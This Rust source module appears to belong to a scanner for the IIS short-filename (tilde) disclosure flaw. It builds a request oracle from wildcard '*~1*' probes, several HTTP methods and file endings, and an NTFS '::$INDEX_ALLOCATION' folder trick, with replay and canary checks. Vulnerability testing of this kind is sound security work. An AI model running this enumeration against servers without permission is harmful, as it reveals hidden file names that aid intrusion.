//! Finds a request form that tells "a short name matches" from "nothing matches", then asks it questions.
use crate::http::{encode, Answer, Client, Stop};
use serde::Serialize;

pub const METHODS: [&str; 3] = ["OPTIONS", "GET", "HEAD"];
const TAILS: [&str; 9] = ["/a.aspx", "/.aspx", "/", "", "/a.asmx", "/a.ashx", "/a.asp", "/a.shtml", "/a.html"];
const CANARY_EVERY: u32 = 100;
const MAX_ODD: u32 = 8;

/// Small random generator with a saved seed, so that a resumed scan asks the same questions.
pub struct Rng(pub u64);
impl Rng {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }
    pub fn letters(&mut self, n: usize) -> String {
        (0..n).map(|_| b"bcdfghjkmpqvwxz"[(self.next() % 15) as usize] as char).collect()
    }
}

#[derive(Clone, Copy, PartialEq, Debug, Serialize)]
enum Compare { Status, Body }

#[derive(Clone, PartialEq, Debug, Serialize)]
struct Sig { status: u16, body: u64 }

impl Sig {
    fn of(a: &Answer, c: Compare) -> Sig {
        Sig { status: a.status, body: if c == Compare::Body { a.sig } else { 0 } }
    }
}

#[derive(Clone, Debug, Serialize)]
pub struct Oracle {
    pub method: String,
    pub tail: String,
    /// Folder part of the path, with `/` or `::$INDEX_ALLOCATION/` at the end.
    pub folder: String,
    pub control: String,
    compare: Compare,
    hit: Sig,
    miss: Sig,
    #[serde(skip)]
    asked: u32,
    #[serde(skip)]
    odd: u32,
    #[serde(skip)]
    pub odd_total: u32,
    /// `?` works as "exactly one or no character", used for names without an ending.
    pub question_mark: bool,
}

impl Oracle {
    pub fn hit_status(&self) -> u16 { self.hit.status }
    pub fn miss_status(&self) -> u16 { self.miss.status }

    /// `folder` ends with `/`. None = no difference seen, so not vulnerable or nothing to find.
    pub fn find(http: &mut Client, rng: &mut Rng, folder: &str, methods: &[String]) -> Result<Option<Oracle>, Stop> {
        let mut folders = vec![folder.to_string()];
        if folder.len() > 1 {
            folders.push(format!("{}::$INDEX_ALLOCATION/", folder.trim_end_matches('/')));
        }
        for f in &folders {
            for m in methods.iter().map(String::as_str) {
                for t in TAILS {
                    let control = rng.letters(6);
                    let other = rng.letters(6);
                    let ask = |http: &mut Client, pat: &str, replay: bool| {
                        http.get_any(m, &format!("{f}{}{t}", encode(pat)), pat, "check: is the server vulnerable", replay)
                            .and_then(|a| if crate::http::is_down(a.status) { Err(Stop::Down(a.status)) } else { Ok(a) })
                    };
                    let (hp, mp) = ("*~1*", format!("{control}*~1*"));
                    let h = ask(http, hp, true)?;
                    let n = ask(http, &mp, true)?;
                    let compare = if h.status != n.status { Compare::Status }
                        else if m == "GET" && h.sig != n.sig { Compare::Body }
                        else { continue };
                    // The same answers must come back, also for another made-up name.
                    let n2 = ask(http, &format!("{other}*~1*"), true)?;
                    let h2 = ask(http, hp, false)?;
                    let (hit, miss) = (Sig::of(&h, compare), Sig::of(&n, compare));
                    if Sig::of(&h2, compare) == hit && Sig::of(&n2, compare) == miss {
                        return Ok(Some(Oracle {
                            method: m.into(), tail: t.into(), folder: f.clone(), control: mp, compare, hit, miss,
                            asked: 0, odd: 0, odd_total: 0, question_mark: false,
                        }));
                    }
                }
            }
        }
        Ok(None)
    }

    pub fn path(&self, pattern: &str) -> String {
        format!("{}{}{}", self.folder, encode(pattern), self.tail)
    }

    /// Does any short name match this pattern?
    pub fn ask(&mut self, http: &mut Client, pattern: &str, why: &str) -> Result<bool, Stop> {
        let before = http.sent;
        let path = self.path(pattern);
        for replay in [true, false] {
            let a = http.get_any(&self.method, &path, pattern, why, replay)?;
            if crate::http::is_down(a.status) {
                return Err(Stop::Down(a.status));
            }
            let s = Sig::of(&a, self.compare);
            if s == self.hit || s == self.miss {
                self.odd = 0;
                if http.sent > before {
                    self.asked += 1;
                    if self.asked.is_multiple_of(CANARY_EVERY) {
                        self.canary(http)?;
                    }
                }
                return Ok(s == self.hit);
            }
        }
        self.odd_total += 1;
        // Special characters are often blocked by filters. Only normal ones count as a warning sign.
        if pattern.chars().all(|c| c.is_ascii_alphanumeric() || "*~._-".contains(c)) {
            self.odd += 1;
            if self.odd >= MAX_ODD {
                return Err(Stop::Changed("neither the known nor the unknown answer came back".into()));
            }
        }
        Ok(false)
    }

    /// Checks now and then that both known answers are still the same.
    fn canary(&mut self, http: &mut Client) -> Result<(), Stop> {
        // Its own generator: a resumed scan must keep asking the same questions elsewhere.
        let made_up = format!("{}*~1*", Rng(0x9E37_79B9 ^ u64::from(self.asked)).letters(6));
        for (pattern, want) in [("*~1*".to_string(), &self.hit), (made_up, &self.miss)] {
            let a = http.get_any(&self.method, &self.path(&pattern), &pattern, "check: does the server still answer the same", false)?;
            if crate::http::is_down(a.status) {
                return Err(Stop::Down(a.status));
            }
            if Sig::of(&a, self.compare) != *want {
                return Err(Stop::Changed(format!("{pattern} gave {}", a.status)));
            }
        }
        Ok(())
    }
}
